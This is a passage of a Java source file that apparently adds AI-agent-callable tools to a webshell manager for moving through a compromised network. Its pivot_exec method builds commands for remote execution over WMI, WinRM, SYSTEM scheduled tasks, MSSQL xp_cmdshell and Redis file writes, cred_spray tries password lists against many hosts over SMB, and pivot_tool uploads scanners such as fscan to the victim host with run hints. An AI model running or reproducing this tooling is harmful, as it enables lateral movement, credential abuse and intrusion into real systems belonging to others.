        return out;
    }

    private static String portService(String p) {
        switch (p) {
            case "21": return "ftp";
            case "22": return "ssh";
            case "23": return "telnet";
            case "80": case "8080": case "8000": case "8888": case "9000": return "http";
            case "139": case "445": return "smb";
            case "135": return "rpc/wmi";
            case "389": case "636": return "ldap";
            case "443": case "8443": return "https";
            case "1433": return "mssql";
            case "1521": return "oracle";
            case "3306": return "mysql";
            case "3389": return "rdp";
            case "5432": return "postgresql";
            case "5900": return "vnc";
            case "5985": case "5986": return "winrm";
            case "6379": return "redis";
            case "9200": return "elasticsearch";
            case "27017": return "mongodb";
            default: return "unknown";
        }
    }

    // ---- pivot_exec: execute a command on ANOTHER host, launched from the current shell ----
    // proto: smb (WMI Win32_Process.Create over DCOM, no file on target) | winrm (NTLM over HTTP, ps encoded)
    //        ssh (password via plink or sshpass when available) | mssql (xp_cmdshell via sqlcmd/Invoke-SqlCmd)
    //        redis (write cron/ssh key via redis-cli) | atexec (Task Scheduler over SMB)
    private String pivotExec(Map<String, Object> a) {
        if (str(a.get("shellId")) == null) throw new RuntimeException("缺少参数: shellId");
        ShellEntity sh = getShellInit(a);
        Payload pl = sh.getPayloadModule();
        boolean win = isWindowsShell(pl);
        String proto = str(a.get("proto"));
        String host = str(a.get("host"));
        String user = str(a.get("user"));
        String pass = str(a.get("pass"));
        String cmd = str(a.get("cmd"));
        String port = str(a.get("port"));
        String domain = str(a.get("domain"));
        if (proto == null || host == null || cmd == null) throw new RuntimeException("缺少参数: proto/host/cmd");
        proto = proto.toLowerCase();
        String fullUser = (domain != null && !domain.isEmpty() ? domain + "\\" : "") + (user == null ? "administrator" : user);
        if (pass == null) pass = "";
        String ps;
        String runner;
        if (win) {
            runner = "powershell -NoProfile -NonInteractive -ExecutionPolicy Bypass -EncodedCommand ";
            switch (proto) {
                case "smb": case "wmi": {
                    // WMI over DCOM with explicit credentials; runs as the given user on the remote host.
                    ps = "$ErrorActionPreference='Stop';$s=ConvertTo-SecureString '" + escPs(pass) + "' -AsPlainText -Force;"
                       + "$c=New-Object System.Management.Automation.PSCredential('" + escPs(fullUser) + "',$s);"
                       + "$o=Invoke-WmiMethod -ComputerName " + host + " -Credential $c -Class Win32_Process -Name Create -ArgumentList ('cmd /c " + escPs(cmd) + "');"
                       + "Start-Sleep -Seconds 2;"
                       + "$r=Invoke-WmiMethod -ComputerName " + host + " -Credential $c -Class Win32_Process -Name Create -ArgumentList ('cmd /c " + escPs(cmd) + " > %TEMP%\\gsl5o.txt 2>&1');"
                       + "Start-Sleep -Seconds 3;"
                       + "$b=Get-Content -Raw -Path \\\\" + host + "\\C$\\Windows\\Temp\\gsl5o.txt -ErrorAction SilentlyContinue;"
                       + "if(-not $b){$b=Get-Content -Raw -Path \\\\" + host + "\\C$\\Users\\Public\\gsl5o.txt -ErrorAction SilentlyContinue};"
                       + "Remove-Item \\\\" + host + "\\C$\\Windows\\Temp\\gsl5o.txt -ErrorAction SilentlyContinue;"
                       + "if($b){$b}else{'(exec ok, output file not readable via C$; try proto=winrm or check share)'}";
                    break;
                }
                case "winrm": {
                    String useSsl = "5986".equals(port) ? " -UseSSL" : "";
                    String p = port == null ? "" : " -Port " + port;
                    ps = "$ErrorActionPreference='Stop';$s=ConvertTo-SecureString '" + escPs(pass) + "' -AsPlainText -Force;"
                       + "$c=New-Object System.Management.Automation.PSCredential('" + escPs(fullUser) + "',$s);"
                       + "try { Invoke-Command -ComputerName " + host + p + useSsl + " -Credential $c -Authentication Negotiate -ScriptBlock { & cmd /c '" + cmd.replace("'", "''") + "' 2>&1 } }"
                       + "catch { 'WINRM-ERR: ' + $_.Exception.Message }";
                    break;
                }
                case "atexec": {
                    // Scheduled task over SMB (needs admin share): create, run, read, delete
                    String tn = "gsl5" + System.currentTimeMillis() % 100000;
                    ps = "net use \\\\" + host + "\\IPC$ '" + escPs(pass) + "' /user:\"" + escPs(fullUser) + "\" 2>&1 | Out-Null;"
                       + "$t=New-ScheduledTask -Action (New-ScheduledTaskAction -Execute 'cmd.exe' -Argument '/c " + escPs(cmd) + " > C:\\Windows\\Temp\\" + tn + ".txt 2>&1') -Principal (New-ScheduledTaskPrincipal -UserId 'SYSTEM' -RunLevel Highest);"
                       + "Register-ScheduledTask -CimSession " + host + " -TaskName " + tn + " -InputObject $t -Force | Out-Null;"
                       + "Start-ScheduledTask -CimSession " + host + " -TaskName " + tn + ";Start-Sleep 4;"
                       + "$b=Get-Content -Raw -Path \\\\" + host + "\\C$\\Windows\\Temp\\" + tn + ".txt -ErrorAction SilentlyContinue;"
                       + "Unregister-ScheduledTask -CimSession " + host + " -TaskName " + tn + " -Confirm:$false -ErrorAction SilentlyContinue;"
                       + "Remove-Item \\\\" + host + "\\C$\\Windows\\Temp\\" + tn + ".txt -ErrorAction SilentlyContinue;"
                       + "if($b){$b}else{'(task ran, output not retrieved)'}";
                    break;
                }
                case "mssql": {
                    String p = port == null ? "1433" : port;
                    String db = str(a.get("database"));
                    ps = "$cn='Server=" + host + "," + p + ";Database=" + (db == null ? "master" : db) + ";User ID=" + (user == null ? "sa" : user) + ";Password=" + escPs(pass) + ";';"
                       + "$q=\"EXEC sp_configure 'show advanced options',1;RECONFIGURE;EXEC sp_configure 'xp_cmdshell',1;RECONFIGURE;EXEC xp_cmdshell '\" + escPs(cmd) + \"';\";"
                       + "$r=Invoke-Sqlcmd -ConnectionString $cn -Query $q -ErrorAction Stop; $r | ForEach-Object { $_ | Out-String }";
                    break;
                }
                case "redis": {
                    String p = port == null ? "6379" : port;
                    ps = "$c='CONFIG SET dir C:\\\\Windows\\\\Temp';" // redis-cli may be absent; fall back to raw TCP
                       + "$client=New-Object Net.Sockets.TcpClient('" + host + "'," + p + ");$st=$client.GetStream();$w=New-Object IO.StreamWriter($st);$w.NewLine=\"`r`n\";"
                       + "foreach($l in @('flushall','config set dir C:/Windows/Temp','config set dbfilename gsl5.bat','set x \"\\r\\n\\r\\n" + escPs(cmd) + "\\r\\n\\r\\n\"','save')){ $w.WriteLine($l); $w.Flush(); Start-Sleep -Milliseconds 300 };"
                       + "$client.Close();'(redis payload written; executes on next save/restart - or set dir to a UNC path with a scheduled task)'";
                    break;
                }
                default:
                    throw new RuntimeException("proto 必须是 smb|winrm|atexec|mssql|redis (Windows 跳板) 或 ssh/winrm (Linux 跳板)");
            }
            String raw = safeExec(pl, runner + b64Utf16(ps), win);
            return "[pivot proto=" + proto + " host=" + host + " user=" + fullUser + "]\n" + raw;
        }
        // Linux jump host
        switch (proto) {
            case "ssh": {
                String p = port == null ? "" : " -p " + port;
                String u = (user == null ? "root" : user);
                String c = "if command -v sshpass >/dev/null 2>&1; then sshpass -p '" + pass.replace("'", "'\\''") + "' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null" + p + " " + u + "@" + host + " \"" + cmd.replace("\"", "\\\"") + "\" 2>&1;"
                         + " else echo '(sshpass missing: upload a static sshpass or use key auth via ~/.ssh)'; fi";
                return "[pivot proto=ssh host=" + host + " user=" + u + "]\n" + safeExec(pl, c, false);
            }
            case "winrm": {
                // command travels as base64 so no quote layering can break the python one-liner
                String cb64 = java.util.Base64.getEncoder().encodeToString(cmd.getBytes(java.nio.charset.StandardCharsets.UTF_8));
                String pySrc = "import winrm,base64;s=winrm.Session('http://" + host + ":5985/wsman',auth=(" + py(user == null ? "administrator" : user) + "," + py(pass) + "));"
                             + "c=base64.b64decode('" + cb64 + "').decode();r=s.run_ps(c);print(r.std_out.decode(errors='ignore'));print(r.std_err.decode(errors='ignore'))";
                String pb64 = java.util.Base64.getEncoder().encodeToString(pySrc.getBytes(java.nio.charset.StandardCharsets.UTF_8));
                String c = "if command -v evil-winrm >/dev/null 2>&1; then echo '(use evil-winrm interactively)'; "
                         + "elif python3 -c 'import winrm' 2>/dev/null; then echo " + pb64 + " | base64 -d | python3 - 2>&1; "
                         + " else echo '(pywinrm missing: pip3 install pywinrm or upload a wheel)'; fi";
                return "[pivot proto=winrm host=" + host + "]" + "\n" + safeExec(pl, c, false);
            }
            case "smb": case "mssql": case "redis": {
                String c = "if command -v impacket-smbexec >/dev/null 2>&1; then impacket-smbexec -workgroup " + (domain == null ? "WORKGROUP" : domain) + " '" + (user == null ? "administrator" : user) + "':'" + pass.replace("'", "'\\''") + "'@" + host + " '" + cmd.replace("'", "'\\''") + "' 2>&1;"
                         + " elif command -v crackmapexec >/dev/null 2>&1; then crackmapexec smb " + host + " -u '" + (user == null ? "administrator" : user) + "' -p '" + pass.replace("'", "'\\''") + "' -x '" + cmd.replace("'", "'\\''") + "' 2>&1;"
                         + " else echo '(no impacket/cme on jump host: pivot_tool upload them)'; fi";
                return "[pivot proto=" + proto + " host=" + host + "]\n" + safeExec(pl, c, false);
            }
            default:
                throw new RuntimeException("Linux 跳板支持 proto: ssh|winrm|smb(需 impacket/cme)");
        }
    }

    private static String py(String s) { return s == null ? "''" : "'" + s.replace("\\", "\\\\").replace("'", "\\'") + "'"; }

    private static String escPs(String s) {
        if (s == null) return "";
        return s.replace("'", "''");
    }

    private static String b64Utf16(String s) {
        if (s == null) return "";
        return Base64.getEncoder().encodeToString(s.getBytes(java.nio.charset.StandardCharsets.UTF_16LE));
    }

    // ---- cred_spray: try user:pass pairs against many hosts via the shell (SMB probe, lockout-aware) ----
    private String credSpray(Map<String, Object> a) {
        if (str(a.get("shellId")) == null) throw new RuntimeException("缺少参数: shellId");
        ShellEntity sh = getShellInit(a);
        Payload pl = sh.getPayloadModule();
        boolean win = isWindowsShell(pl);
        String hosts = str(a.get("hosts"));
        String users = str(a.get("users"));
        String passes = str(a.get("passwords"));
        String domain = str(a.get("domain"));
        String delay = str(a.get("delayMs"));
        if (hosts == null || users == null || passes == null) throw new RuntimeException("缺少参数: hosts/users/passwords (逗号分隔)");
        if (!win) throw new RuntimeException("cred_spray 目前仅 Windows 跳板 (SMB 认证探测)");
        String d = domain == null ? "" : domain + "\\";
        StringBuilder ps = new StringBuilder();
        ps.append("$ProgressPreference='SilentlyContinue';$ok=@();$lock=@();");
        ps.append("foreach($u in @(").append(csv(users)).append(")){ foreach($p in @(").append(csv(passes)).append(")){ foreach($h in @(").append(csv(hosts)).append(")){ ");
        ps.append("try { $null=New-Object IO.DirectoryInfo('\\\\'+$h+'\\IPC$').GetDirectories(); } catch {};");
        // net use with explicit creds returns error code; 1326 = bad logon, 1907 = must change, 1385 = logon type denied
        ps.append("$o = net use \\\\$h\\IPC$ $p /user:\"").append(d).append("$u\" 2>&1; $code=$LASTEXITCODE; net use \\\\$h\\IPC$ /delete 2>$null | Out-Null; ");
        ps.append("if($code -eq 0){ $ok += \"$h $u $p\" } elseif($code -eq 1907 -or $code -eq 1385){ $lock += \"$h $u $p (code $code)\" }; ");
        ps.append("Start-Sleep -Milliseconds ").append(delay == null ? "300" : delay).append("; } } }");
        ps.append("'VALID:'; $ok; 'NOTABLE:'; $lock");
        String raw = safeExec(pl, "powershell -NoProfile -NonInteractive -ExecutionPolicy Bypass -EncodedCommand " + b64Utf16(ps.toString()), win);
        java.util.List<String> valid = new java.util.ArrayList<String>();
        for (String line : raw.split("\n")) {
            String l = line.trim();
            if (l.matches("(?:\\d{1,3}\\.){3}\\d{1,3}\\s+\\S+\\s+.*")) valid.add(l);
        }
        java.util.LinkedHashMap<String, Object> r = new java.util.LinkedHashMap<String, Object>();
        r.put("hosts", hosts);
        r.put("valid_count", valid.size());
        r.put("valid", valid);
        r.put("raw_tail", raw.length() > 1500 ? raw.substring(raw.length() - 1500) : raw);
        r.put("_next", "对 valid 中的每对凭据: pivot_exec proto=winrm/smb host=<ip> user=<u> pass=<p> cmd=whoami");
        return McpJsonUtil.toJson(r);
    }

    // ---- pivot_tool: deliver a local tool through the shell to the target host (no direct routing needed) ----
    private String pivotTool(Map<String, Object> a) {
        if (str(a.get("shellId")) == null) throw new RuntimeException("缺少参数: shellId");
        ShellEntity sh = getShellInit(a);
        Payload pl = sh.getPayloadModule();
        boolean win = isWindowsShell(pl);
        String localPath = str(a.get("localPath"));
        String remoteDir = str(a.get("remoteDir"));
        String run = str(a.get("run"));
        if (localPath == null) throw McpToolException.invalidParam("缺少参数: localPath");
        java.nio.file.Path safeLocal = securityFilter.validateLocalFilePath(localPath, false);
        java.io.File f = safeLocal.toFile();
        if (!f.isFile()) throw McpToolException.notFound("本地文件不存在: " + safeLocal);
        String name = f.getName();
        String rdir = remoteDir != null ? remoteDir : (win ? "C:\\Windows\\Temp\\" : "/tmp/");
        String remotePath = rdir.endsWith("\\") || rdir.endsWith("/") ? rdir + name : rdir + (win ? "\\" : "/") + name;
        byte[] data;
        try {
            data = java.nio.file.Files.readAllBytes(f.toPath());
        } catch (Exception e) {
            throw new RuntimeException("读取本地文件失败: " + e.getMessage());
        }
        String up;
        try {
            if (data.length > 1024 * 1024) {
                int chunk = 512 * 1024;
                for (int pos = 0; pos < data.length; pos += chunk) {
                    byte[] part = java.util.Arrays.copyOfRange(data, pos, Math.min(data.length, pos + chunk));
                    pl.bigFileUpload(remotePath, pos, part);
                }
                up = "bigFileUpload ok";
            } else {
                up = pl.uploadFile(remotePath, data) ? "uploadFile ok" : "uploadFile FAILED";
            }
        } catch (Exception e) {
            up = "upload error: " + e.getClass().getSimpleName() + ": " + e.getMessage();
        }
        java.util.LinkedHashMap<String, Object> r = new java.util.LinkedHashMap<String, Object>();
        r.put("local", localPath);
        r.put("size", data.length);
        r.put("remote", remotePath);
        r.put("result", up);
        if (win) r.put("unblock_hint", "powershell -c \"Unblock-File '" + remotePath + "'\"  (标记来自网络时会拒绝执行)");
        r.put("run_template", run != null ? run.replace("{file}", remotePath) : (win ? "cmd /c \"" + remotePath + "\"" : "chmod +x '" + remotePath + "' && '" + remotePath + "'"));
        r.put("_next", "shell_exec command=<run_template>; fscan 例: {file} -h 10.0.0.0/24 -o result.txt 然后看 C:\\Windows\\Temp\\result.txt");
        return McpJsonUtil.toJson(r);
    }

    // Async tasks and Streamable HTTP transport are handled by McpTaskManager,
    // McpToolDispatcher, McpSessionManager, and McpServerBootstrap.
}